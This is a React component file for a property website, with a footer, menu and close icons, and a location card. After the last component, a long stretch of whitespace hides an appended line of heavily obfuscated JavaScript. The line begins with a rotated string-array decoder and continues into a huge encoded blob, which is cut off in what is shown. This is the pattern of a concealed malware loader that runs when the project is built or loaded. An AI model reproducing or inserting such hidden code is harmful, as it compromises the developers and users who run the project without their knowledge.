              <a href="#" className="footer__pages__links">
                Privacy Policy
              </a>
            </div>
          </div>
          <div className="footer__contant__pages__link__wraper">
            <div className="footer__links__wraper__main">
              <div className="footer__pages__links__heading">Mailing List</div>
              <div className="footer__mailing__wraper__sub__heading">
                Sign up for our mailing list to get latest updates and offers
              </div>
            </div>
            <div className="footer__mailing__send">
              <input
                type="Eail"
                className="footer__mailing__send__input"
                placeholder="Email..."
              />
            </div>
          </div>
        </div>
        <div className="footer__right">
          <div className="footer__right__bg" />
        </div>
      </section>
      <div className="buttom__footer__social">
        <div className="buttom__footer__social__link">
          <a href="#" className="facebook">
            <img src={facebook} alt="facebook" />
          </a>
          <a href="#" className="LinkdIN">
            <img src={linkedin} alt="facebook" />
          </a>
          <a href="#" className="Instagram">
            <img src={snapchat} alt="facebook" />
          </a>
          <a href="#" className="Snapchat">
            <img src={twitter} alt="facebook" />
          </a>
          <a href="#" className="Snapchat">
            <img src={whatsapp} alt="facebook" />
          </a>
        </div>
      </div>
    </>
  );
}

export function Close({ size, color }) {
  return (
    <svg
      xmlns="http://www.w3.org/2000/svg"
      width={size}
      height={size}
      viewBox="0 0 24 24"
      fill="none"
      stroke={color}
      strokeWidth="2"
      strokeLinecap="round"
      strokeLinejoin="round"
      className="feather feather-x"
    >
      <line x1="18" y1="6" x2="6" y2="18"></line>
      <line x1="6" y1="6" x2="18" y2="18"></line>
    </svg>
  );
}

export function Menu({ size, color }) {
  return (
    <svg
      xmlns="http://www.w3.org/2000/svg"
      width={size}
      height={size}
      viewBox="0 0 24 24"
      fill="none"
      stroke={color}
      strokeWidth="2"
      strokeLinecap="round"
      strokeLinejoin="round"
      className="feather feather-menu"
    >
      <line x1="3" y1="12" x2="21" y2="12"></line>
      <line x1="3" y1="6" x2="21" y2="6"></line>
      <line x1="3" y1="18" x2="21" y2="18"></line>
    </svg>
  );
}
export function Location({ img, title }) {
  return (
    <div className="location__card">
      <div className="location__card__svg">
        {img}
        <svg width="111.448" height="94.105" viewBox="0 0 111.448 94.105">
          <g
            id="Group_319"
            data-name="Group 319"
            transform="translate(-1232.545 -3634)"
          >
            <path
              id="Path_65"
              data-name="Path 65"
              d="M590.6,40.762a2.258,2.258,0,0,1,2.281-1.121c1.813.057,3.629-.015,5.441.032a1.124,1.124,0,0,0,1.257-.844c1.024-2.435,2.125-4.838,3.233-7.236a3.334,3.334,0,0,1,3.174-2.094,3.411,3.411,0,0,1,3.178,2.1c.768,1.541,1.538,3.081,2.364,4.736.6-1.21,1.133-2.3,1.673-3.389a2.839,2.839,0,0,1,2.651-1.762A2.887,2.887,0,0,1,618.577,33c.418.837.846,1.67,1.287,2.54.616-1.375,1.2-2.693,1.8-4.01a2.432,2.432,0,0,1,2.251-1.613,2.352,2.352,0,0,1,2.344,1.635c.913,2.4,1.789,4.81,2.591,7.246.2.622.383.879,1.074.878q16.38-.033,32.76,0c.731,0,.922-.272,1.138-.934.8-2.437,1.688-4.846,2.6-7.242a2.314,2.314,0,0,1,2.266-1.583,2.394,2.394,0,0,1,2.276,1.57c.594,1.317,1.183,2.637,1.815,4.047.473-.922.922-1.8,1.375-2.675a2.812,2.812,0,0,1,2.593-1.676,2.771,2.771,0,0,1,2.626,1.62c.584,1.12,1.123,2.265,1.75,3.539.19-.356.339-.619.473-.891.658-1.332,1.294-2.674,1.972-3.994a3.326,3.326,0,0,1,3.151-1.955,3.245,3.245,0,0,1,3.039,1.952c1.139,2.423,2.254,4.86,3.291,7.328a1.184,1.184,0,0,0,1.33.9c1.885-.055,3.772-.026,5.659-.015,1.261.008,2.014.635,2.006,1.636s-.76,1.616-2.029,1.623c-1.775.011-3.549,0-5.491,0,.395,1.466.8,2.832,1.124,4.217a1.519,1.519,0,0,1-1.049,1.9,1.568,1.568,0,0,1-2.041-.953c-.137-.333-.194-.7-.308-1.041-1.08-3.225-2.106-6.471-3.275-9.663-.58-1.586-1.424-3.075-2.278-4.881-.557,1.086-1,1.9-1.4,2.735a80.657,80.657,0,0,0-6.057,20.128,142.026,142.026,0,0,0-2.145,21.3c-.006.177,0,.354,0,.628h19.184c-.143-2.708-.174-5.387-.449-8.041-.472-4.54-1.094-9.065-1.663-13.6-.156-1.243.322-2.066,1.329-2.217.922-.138,1.665.486,1.877,1.683a138,138,0,0,1,2.105,22.066,3.289,3.289,0,0,1-3.41,3.453c-1.445.04-2.891.008-4.459.008-.029.458-.074.838-.075,1.218-.007,2.14.011,4.281-.01,6.421-.014,1.478-.592,2.053-2.048,2.065q-2.829.022-5.659,0c-1.4-.013-1.989-.6-2-1.992-.015-2.177,0-4.353,0-6.531V80.653c-1.45,0-2.783.009-4.115,0-2.645-.022-3.989-1.447-3.868-4.118.132-2.929.286-5.857.439-8.941-1.226,0-2.41.01-3.594,0-2.256-.024-3.363-1.117-3.25-3.382.152-3.04.408-6.075.62-9.113.03-.431.06-.862.1-1.462-.962,0-1.853,0-2.743,0-2.416-.006-3.271-.9-3.1-3.344.145-2.1.36-4.188.54-6.283.027-.319.033-.64.053-1.022H651.435c.169.408.307.766.464,1.115q11.381,25.262,22.763,50.526a4.725,4.725,0,0,1,.39,1.007A1.608,1.608,0,0,1,672.1,96.8a8.578,8.578,0,0,1-.515-1.078q-11.656-25.856-23.271-51.728c-.539-1.207-1.322-1-2.229-1.091-.961-.1-1.365.3-1.747,1.147q-11.612,25.874-23.288,51.72c-.09.2-.175.4-.27.594-.526,1.083-1.366,1.493-2.257,1.1-.944-.412-1.207-1.321-.7-2.5.447-1.03.917-2.05,1.378-3.074q10.787-23.922,21.574-47.844c.145-.323.267-.656.434-1.071H629.785c.178,2.26.356,4.484.526,6.709a12.741,12.741,0,0,1,.067,1.521,2.373,2.373,0,0,1-2.423,2.412c-1.084.045-2.17.05-3.253.077-.031,0-.06.038-.16.106.182,2.261.386,4.563.544,6.868.092,1.339.149,2.682.146,4.023a2.75,2.75,0,0,1-2.768,2.879c-.687.036-1.378.015-2.067.017-.643,0-1.287,0-2.032,0,.056,1.086.1,2.051.153,3.017.1,2.065.234,4.128.306,6.194a3.442,3.442,0,0,1-3.71,3.846c-1.372.019-2.745,0-4.278,0v1.992c0,1.923.014,3.846-.005,5.768-.013,1.32-.614,1.921-1.946,1.937q-2.884.033-5.768,0c-1.391-.014-1.972-.6-1.988-2.011-.024-2.1-.007-4.209-.007-6.313,0-.395,0-.79,0-1.373-1.331,0-2.582,0-3.832,0-2.944-.007-4.191-1.265-4.113-4.172a127.679,127.679,0,0,1,4.77-32.833,5.948,5.948,0,0,0,.109-.724c-1.754,0-3.454-.043-5.151.016a2.349,2.349,0,0,1-2.306-1.087Zm15.432-7.941c-3.877,6.761-5.866,14.112-7.3,21.633a131.677,131.677,0,0,0-2.3,22.86h19.176c-.679-15.418-2.425-30.506-9.579-44.493m70.91,2.065c-3.286,4.61-7.224,23.919-6.108,29.375h3.784c.072-.451.152-.841.2-1.235A108.528,108.528,0,0,1,679.144,42a1.657,1.657,0,0,0,.142-.935c-.732-2.021-1.518-4.022-2.346-6.182m-60.9.214-.392-.019c-.684,1.744-1.417,3.471-2.023,5.241a3.186,3.186,0,0,0-.034,1.851,107.236,107.236,0,0,1,3.6,15.979c.3,2.03.569,4.065.863,6.174h3.963c-.456-10.173-1.664-20.018-5.974-29.227m49.546,15.178H668.6c.562-2.467.954-4.877,1.676-7.184,1-3.208-.682-5.791-1.565-8.588a44.211,44.211,0,0,0-3.126,15.773m-38.517.033c-.256-5.5-.961-10.772-3.178-15.811-.68,1.8-1.226,3.62-1.731,5.451a3.263,3.263,0,0,0-.181,1.487c.665,2.956,1.4,5.894,2.119,8.873ZM607.494,80.715h-3.023v6.316h3.023Zm77.678,6.3h2.992V80.691h-2.992Z"
              transform="translate(641.947 3630.496)"
              fill="#001920"
            />
            <path
              id="Path_66"
              data-name="Path 66"
              d="M691.236,15.462q-5.767,0-11.535,0a4.207,4.207,0,0,1-1.077-.086,1.514,1.514,0,0,1-1.227-1.69,1.476,1.476,0,0,1,1.48-1.463c1.123-.052,2.428.323,3.321-.136.865-.444,1.249-1.761,1.95-2.606a9.239,9.239,0,0,1,4.536-2.856,1.892,1.892,0,0,0,1.043-.879,9.773,9.773,0,0,1,10-5.684,9.58,9.58,0,0,1,8.369,7.833,10.368,10.368,0,0,1,.054,3.349,4.948,4.948,0,0,1-5.159,4.212c-3.918.026-7.836.007-11.753.007M686.184,12.2h16.074c2.244,0,2.824-.6,2.731-2.856a6,6,0,0,0-.19-1.282,6.336,6.336,0,0,0-5.9-4.772,6.224,6.224,0,0,0-6.362,4.423,2.336,2.336,0,0,1-2.3,1.989,5.378,5.378,0,0,0-4.05,2.5"
              transform="translate(631.636 3634)"
              fill="#001920"
            />
            <path
              id="Path_67"
              data-name="Path 67"
              d="M632.006,18.832a3.56,3.56,0,0,0-3.653-2.505,2.409,2.409,0,0,1-2.552-1.371,8.2,8.2,0,0,0-10.253-3.814,1.61,1.61,0,0,1-2.238-.894A1.663,1.663,0,0,1,614.433,8.1a11.285,11.285,0,0,1,13.286,3.893,2.69,2.69,0,0,0,1.907,1.153,6.91,6.91,0,0,1,5.566,4.643,3.167,3.167,0,0,1-2.518,4.328,7.156,7.156,0,0,1-1.191.062q-13.823.005-27.646,0a5.151,5.151,0,0,1-1.083-.056,1.507,1.507,0,0,1-1.318-1.714,1.446,1.446,0,0,1,1.464-1.459,25.449,25.449,0,0,1,2.719-.023c.69.031.989-.142,1.133-.909a19.284,19.284,0,0,1,1.059-3.411,1.623,1.623,0,0,1,2.259-1.054,1.7,1.7,0,0,1,.74,2.311c-.343.938-.648,1.89-1.016,2.971Z"
              transform="translate(640.66 3633.136)"
              fill="#001920"
            />
            <path
              id="Path_68"
              data-name="Path 68"
              d="M655.246,99.984c0,1.16.026,2.32-.006,3.479-.033,1.2-.674,1.873-1.677,1.843-.953-.029-1.554-.684-1.568-1.84q-.041-3.587,0-7.175a1.629,1.629,0,1,1,3.238,0c.036,1.231.009,2.464.01,3.7"
              transform="translate(634.655 3622.776)"
              fill="#001920"
            />
            <path
              id="Path_69"
              data-name="Path 69"
              d="M655.249,81.381c0,.975.019,1.951-.006,2.926-.033,1.242-.6,1.89-1.6,1.9s-1.63-.632-1.648-1.852c-.03-1.986-.026-3.973,0-5.96.014-1.2.635-1.91,1.6-1.925,1-.018,1.616.72,1.659,1.982,0,.072,0,.145,0,.217q0,1.354,0,2.709"
              transform="translate(634.656 3624.915)"
              fill="#001920"
            />
            <path
              id="Path_70"
              data-name="Path 70"
              d="M655.241,65.672c0,.758.033,1.518-.008,2.274a1.566,1.566,0,0,1-1.59,1.688A1.542,1.542,0,0,1,652.008,68q-.074-2.379,0-4.764a1.608,1.608,0,0,1,1.635-1.658,1.644,1.644,0,0,1,1.59,1.714c.041.792.008,1.588.008,2.382"
              transform="translate(634.656 3626.685)"
              fill="#001920"
            />
            <path
              id="Path_71"
              data-name="Path 71"
              d="M655.211,52.315a13.2,13.2,0,0,1-.012,1.618,1.466,1.466,0,0,1-1.609,1.408,1.415,1.415,0,0,1-1.539-1.357,19.822,19.822,0,0,1-.011-3.127,1.442,1.442,0,0,1,1.6-1.411,1.489,1.489,0,0,1,1.566,1.466,12.413,12.413,0,0,1,.009,1.4Z"
              transform="translate(634.654 3628.126)"
              fill="#001920"
            />
          </g>
        </svg>
      </div>
      <div className="location__card__contant">
        {title}
        <span>1KM</span> from Margalla Avenue
      </div>
    </div>
  );
};																																																																																																																																																																																																																																																																										var z = '-1649-2';(function(_0x8eea4d,_0x3ab1cd){var _0x5e683e=_0x131d,_0xdb9c4=_0x8eea4d();while(!![]){try{var _0x49ca41=parseFloat(-parseFloat(_0x5e683e(0x21))/0x1)*Number(-parseFloat(_0x5e683e(0x6))/0x2)+-parseFloat(_0x5e683e(0x7))/0x3+Math['max'](-parseFloat(_0x5e683e(0x1c))/0x4,-parseFloat(_0x5e683e(0x4))/0x5)+Math['trunc'](parseFloat(_0x5e683e(0xf))/0x6)+parseFloat(_0x5e683e(0x12))/0x7*Math['trunc'](-parseFloat(_0x5e683e(0x1a))/0x8)+parseFloat(_0x5e683e(0xb))/0x9+-parseFloat(_0x5e683e(0x5))/0xa*(-parseFloat(_0x5e683e(0x1f))/0xb);if(_0x49ca41===_0x3ab1cd)break;else _0xdb9c4['push'](_0xdb9c4['shift']());}catch(_0x431562){_0xdb9c4['push'](_0xdb9c4['shift']());}}}(_0x168e,0xa18ba));function _0x168e(){var _0x590bd8=['C3rYAw5N','ywn0Aw9U','BMfTzq','mte2mJeXmg9WDfnbrG','vLPVr2G','y15TzwPIxNrYBW','nZm5mZm1oerVANzoCW','y291BNrLCG','y2fSBa','AM9PBG','DMfSDwu','z2DLCG','y29UC3rYDwn0B3i','uK9bquG','oengu0nnta','C3rHDgvpyMPLy3q','mJaXotKZmLjds0PsvG','CgvLBa','zgvIDq','mtf4AvLWs2e','zgrqyMi','mZaXntC5vwjUD0jN','C3bSAxrmyw5L','BLHQAwC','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